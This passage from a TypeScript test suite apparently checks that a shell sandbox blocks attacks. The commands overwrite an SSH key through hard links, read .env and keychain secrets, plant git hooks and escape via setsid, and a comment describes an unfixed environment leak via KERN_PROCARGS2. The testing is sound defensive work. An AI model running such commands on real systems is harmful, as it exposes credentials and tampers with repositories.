      expect(readFileSync(outsideFile, "utf8")).toBe("LATE-ORIGINAL\n");
    } finally {
      rmSync(join(P, "late-link.txt"), { force: true });
      rmSync(outsideFile, { force: true });
    }
  });

  test("a hard link to an outside file inside node_modules cannot be written either", async () => {
    const outsideFile = join(OUT, "nm-orig.txt");
    writeFileSync(outsideFile, "NM-ORIGINAL\n");
    linkSync(outsideFile, join(P, "node_modules", "x", "linked.js"));
    try {
      await attack("echo PWNED > node_modules/x/linked.js");
      expect(readFileSync(outsideFile, "utf8")).toBe("NM-ORIGINAL\n");
    } finally {
      rmSync(join(P, "node_modules", "x", "linked.js"), { force: true });
      rmSync(outsideFile, { force: true });
    }
  });

  test("a hard link to a home secret cannot be used to overwrite it (reading such an alias is the by-name ceiling)", async () => {
    linkSync(secrets.ssh.path, join(P, "ssh-link.txt"));
    try {
      await outside("echo PWNED > ssh-link.txt"); // positive control: unsandboxed, the write reaches the secret
      expect(readFileSync(secrets.ssh.path, "utf8")).toBe("PWNED\n");
      writeFileSync(secrets.ssh.path, secrets.ssh.marker + "\n");
      await attack("echo PWNED > ssh-link.txt");
      expect(readFileSync(secrets.ssh.path, "utf8")).toBe(secrets.ssh.marker + "\n");
    } finally {
      rmSync(join(P, "ssh-link.txt"), { force: true });
    }
  });
});

// ---------------------------------------------------------------- review findings (Astra, PR 1)
suite("review findings: directory binds, renamed parents, spawn-time scan, narrow system reads", () => {
  test("a socket and a secret inside node_modules and .git/hooks stay masked (mount order)", async () => {
    const nmSecret = plant("nm-secret", join(P, "node_modules", "x", ".env"));
    const servers: Server[] = [];
    let hits = 0;
    for (const rel of [join("node_modules", "x", "svc.sock"), join(".git", "hooks", "h.sock")]) {
      const srv = createServer((c) => (hits++, c.end("REACHED\n")));
      await new Promise<void>((r) => srv.listen(join(P, rel), r));
      servers.push(srv);
    }
    try {
      const control = await outside(`cat node_modules/x/.env; ${unixProbe("node_modules/x/svc.sock")}; ${unixProbe(".git/hooks/h.sock")}`);
      expect(control.out).toContain(nmSecret);
      expect(hits).toBe(2);
      await attack(`cat node_modules/x/.env; ${unixProbe("node_modules/x/svc.sock")} 2>&1; ${unixProbe(".git/hooks/h.sock")} 2>&1`);
      expect(hits).toBe(2);
    } finally {
      for (const srv of servers) srv.close();
      rmSync(join(P, "node_modules", "x", "svc.sock"), { force: true });
      rmSync(join(P, ".git", "hooks", "h.sock"), { force: true });
      rmSync(join(P, "node_modules", "x", ".env"), { force: true });
      delete secrets["nm-secret"];
    }
  });

  test("renaming the parent of a hard-linked file does not unprotect it", async () => {
    const orig = join(OUT, "p13a.txt");
    writeFileSync(orig, "ORIG-13A\n");
    mkdirSync(join(P, "sub13a"));
    linkSync(orig, join(P, "sub13a", "shared.txt"));
    try {
      await outside("mv sub13a moved13a && echo CHANGED > moved13a/shared.txt && mv moved13a sub13a"); // positive control
      expect(readFileSync(orig, "utf8")).toBe("CHANGED\n");
      writeFileSync(orig, "ORIG-13A\n");
      await attack("mv sub13a moved13a 2>&1; echo CHANGED > moved13a/shared.txt 2>&1; echo CHANGED > sub13a/shared.txt 2>&1");
      expect(readFileSync(orig, "utf8")).toBe("ORIG-13A\n");
    } finally {
      for (const d of ["sub13a", "moved13a"]) rmSync(join(P, d), { recursive: true, force: true });
      rmSync(orig, { force: true });
    }
  });

  test("renaming .git, editing its config and hooks, and renaming it back changes nothing", async () => {
    const config = join(P, ".git", "config");
    const before = readFileSync(config, "utf8");
    await outside("mv .git .git.bak && echo '[alias]' >> .git.bak/config && echo x > .git.bak/hooks/ctl-hook && mv .git.bak .git"); // positive control
    expect(readFileSync(config, "utf8")).not.toBe(before);
    expect(existsSync(join(P, ".git", "hooks", "ctl-hook"))).toBe(true);
    writeFileSync(config, before);
    rmSync(join(P, ".git", "hooks", "ctl-hook"));
    await attack("mv .git .git.bak 2>&1; echo '[alias]' >> .git.bak/config 2>&1; echo x > .git.bak/hooks/pre-commit 2>&1; mv .git.bak .git 2>&1");
    expect(readFileSync(config, "utf8")).toBe(before);
    expect(existsSync(join(P, ".git", "hooks", "pre-commit"))).toBe(false);
    expect(existsSync(join(P, ".git.bak"))).toBe(false);
  });

  test("renaming node_modules, or the directory holding a masked socket, does not unprotect them", async () => {
    const sockDir = join(P, "sockdir");
    mkdirSync(sockDir);
    let hits = 0;
    const srv = createServer((c) => (hits++, c.end("REACHED\n")));
    await new Promise<void>((r) => srv.listen(join(sockDir, "s.sock"), r));
    try {
      await attack(`mv node_modules nm2 2>&1; echo evil > nm2/x/index.js 2>&1; mv sockdir moved 2>&1; ${unixProbe("moved/s.sock")} 2>&1`);
      expect(readFileSync(join(P, "node_modules", "x", "index.js"), "utf8")).toBe("module.exports = 1;\n");
      expect(hits).toBe(0);
      expect(existsSync(join(P, "nm2"))).toBe(false);
    } finally {
      srv.close();
      rmSync(sockDir, { recursive: true, force: true });
      rmSync(join(P, "moved"), { recursive: true, force: true });
    }
  });

  test("a socket and a hard link that appear after the approval but before the spawn are covered", async () => {
    const late = join(P, "spawn-race.sock");
    const orig = join(OUT, "spawn-race.txt");
    writeFileSync(orig, "RACE-ORIG\n");
    let hits = 0;
    const srv = createServer((c) => (hits++, c.end("REACHED\n")));
    try {
      await attack(`${unixProbe(late)} 2>&1; echo PWNED > spawn-race-link.txt 2>&1`, {
        before: () => {
          // runs after prepare()/mark()/take(), before the hook builds the command
          linkSync(orig, join(P, "spawn-race-link.txt"));
          srv.listen(late);
        },
      });
      await new Promise((r) => setTimeout(r, 50));
      expect(hits).toBe(0);
      expect(readFileSync(orig, "utf8")).toBe("RACE-ORIG\n");
    } finally {
      srv.close();
      rmSync(late, { force: true });
      rmSync(join(P, "spawn-race-link.txt"), { force: true });
      rmSync(orig, { force: true });
    }
  });

  test("certificates stay readable, private key material under /etc/ssl does not", async () => {
    const r = await inSandbox(`ls /etc/ssl/certs | head -1; echo RAN-OK`);
    expect(r.out.split("\n")[0].trim().length).toBeGreaterThan(0);
    expect(r.out).toContain("RAN-OK");
    const priv = Object.entries(secrets).filter(([, v]) => /\/freepi-test\.key$/.test(v.path));
    if (!priv.length) console.log("shell-sandbox attacks: no synthetic /etc/ssl private key could be planted here (needs root); covered by profile/argument unit tests");
    for (const [, v] of priv) {
      const control = await outside(`cat '${v.path}'`);
      expect(control.out).toContain(v.marker);
      await attack(`cat '${v.path}'; ls '${join(v.path, "..")}'`);
    }
  });

  if (IS_MAC) {
    test("a setsid'd descendant that closes every fd and scrubs its environment still dies at finish (macOS)", async () => {
      const id = `call-optout-${seq++}`;
      expect(sb.prepare(id, P)).toEqual({ ready: true });
      sb.mark(id, "sandboxed");
      const run = sb.take(id);
      if (run.mode !== "sandboxed") throw new Error("expected sandboxed");
      const ctx = run.hook({
        command: `perl -MPOSIX -e 'POSIX::setsid(); close(STDIN); for my $fd (3..255){POSIX::close($fd)} delete $ENV{FREEPI_HIVE_CALL}; exec "sleep","318"' >/dev/null 2>&1 & echo $! > "$TMPDIR/pid"; sleep 0.3; echo RAN-OK`,
        cwd: P,
        env: hostEnv(),
      });
      const r = await exec(run.shell, ["-c", ctx.command], ctx.cwd, ctx.env);
      expect(r.out).toContain("RAN-OK");
      const pid = Number(readFileSync(join(ctx.env.TMPDIR as string, "pid"), "utf8").trim());
      expect(() => process.kill(pid, 0)).not.toThrow(); // really alive before finish
      run.finish();
      let alive = true;
      for (let i = 0; i < 100 && alive; i++) {
        try {
          process.kill(pid, 0);
          await new Promise((res) => setTimeout(res, 50));
        } catch {
          alive = false;
        }
      }
      if (alive) process.kill(pid, "SIGKILL");
      expect(alive).toBe(false);
    });

    // Known residual (no sandbox rule can close it; see the plan's residual risk): a sandboxed
    // process can read the initial environment of any same-user host process, including the
    // CLI's, through sysctl KERN_PROCARGS2. Probed with: process-info*, sysctl-read name
    // filters and syscall-unix filters; the kernel path makes no sandbox check at all.
    test.todo("a sandboxed command cannot read a same-user host process's environment (sysctl KERN_PROCARGS2)", () => {});
  }
});

// ---------------------------------------------------------------- macOS brokers
if (IS_MAC) {
  suite("brokers (macOS): keychain and preferences daemons", () => {
    test("a keychain item is found outside the sandbox and not inside; defaults read returns nothing inside", async () => {
      const kc = join(P, "test.keychain-db");
      const value = mark("keychain-value");
      const run = (args: string[]) => spawnSync("/usr/bin/security", args, { encoding: "utf8", timeout: 20_000 });
      try {
        expect(run(["create-keychain", "-p", "pw", kc]).status).toBe(0);
        run(["unlock-keychain", "-p", "pw", kc]);
        expect(run(["add-generic-password", "-a", "freepi", "-s", "freepi-test", "-w", value, "-A", kc]).status).toBe(0);
        const control = await outside(`security find-generic-password -s freepi-test -w '${kc}' 2>&1`);
        expect(control.out).toContain(value); // positive control
        const r = await inSandbox(`security find-generic-password -s freepi-test -w '${kc}' 2>&1; echo RAN-OK`);
        expect(r.out).toContain("RAN-OK");
        expect(r.out).not.toContain(value);
      } finally {
        run(["delete-keychain", kc]);
        rmSync(kc, { force: true });
      }
    });
    test("defaults read NSGlobalDomain AppleLanguages prints a value outside and nothing inside", async () => {
      const control = await outside("defaults read NSGlobalDomain AppleLanguages 2>&1");
      const language = /"?([A-Za-z]{2,3}(?:-[A-Za-z0-9]+)*)"?\s*\n\)/.exec(control.out)?.[1];
      expect(language).toBeTruthy(); // positive control: the preferences daemon answers outside
      const r = await inSandbox("defaults read NSGlobalDomain AppleLanguages 2>&1; echo RAN-OK");
      expect(r.out).toContain("RAN-OK");
      expect(r.out).not.toContain(language as string);
    });
  });
}

// ---------------------------------------------------------------- dev work
suite("dev work keeps working", () => {
  test("git status, add, commit, diff and log", async () => {
    const r = await inSandbox(
      `echo more >> README.md; git diff --stat | head -1; git add README.md; git -c user.email=a@b -c user.name=t commit -qm devwork && git log --oneline | head -1; echo RAN-OK`,
    );
    expect(r.out).toContain("README.md");
    expect(r.out).toContain("devwork");
    expect(r.out).toContain("RAN-OK");
    git(P, "reset", "-q", "--hard", "HEAD~1");
  });
  test("python3 -c runs", async () => {
    expect((await inSandbox(`python3 -c "print(6*7)"`)).out).toContain("42");
  });
  test("node -e and bun test run when their runtimes are readable by the sandbox", async () => {
    // Real-home toolchain roots (nvm, bun) are what a host actually has; use them for runtime tests only.
    const real = createShellSandbox({ home: homedir() });
    const node = spawnSync("sh", ["-c", "command -v node"], { encoding: "utf8" }).stdout.trim();
    const bun = spawnSync("sh", ["-c", "command -v bun"], { encoding: "utf8" }).stdout.trim();
    const env = hostEnv({ PATH: `${process.env.PATH}` });
    const dir = mkdtempSync(join(realpathSync(tmpdir()), "sbx-dev-"));
    try {
      writeFileSync(join(dir, "a.test.ts"), `import {test,expect} from "bun:test"; test("x",()=>expect(1+1).toBe(2));\n`);
      git(dir, "init", "-q", ".");
      let ran = 0;
      if (node) {
        const r = await inSandbox(`node -e "console.log('NODE-'+(40+2))" 2>&1; echo RAN-OK`, { cwd: dir, env, box: real });
        if (r.out.includes("NODE-42")) ran++;
        else console.log(`shell-sandbox attacks: node at ${node} is not readable inside (not a toolchain root of this host): ${r.out.trim().slice(0, 120)}`);
      }
      if (bun) {
        const r = await inSandbox(`bun test 2>&1; echo RAN-OK`, { cwd: dir, env, box: real });
        if (r.out.includes("1 pass")) ran++;
        else console.log(`shell-sandbox attacks: bun at ${bun} did not run inside: ${r.out.trim().slice(0, 160)}`);
      }
      console.log(`shell-sandbox attacks: dev-work runtimes that ran inside the sandbox: ${ran} of ${[node, bun].filter(Boolean).length} found (node=${node || "none"}, bun=${bun || "none"})`);
      if (REQUIRE && (node || bun) && ran === 0) throw new Error("neither node nor bun ran inside the sandbox");
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
});
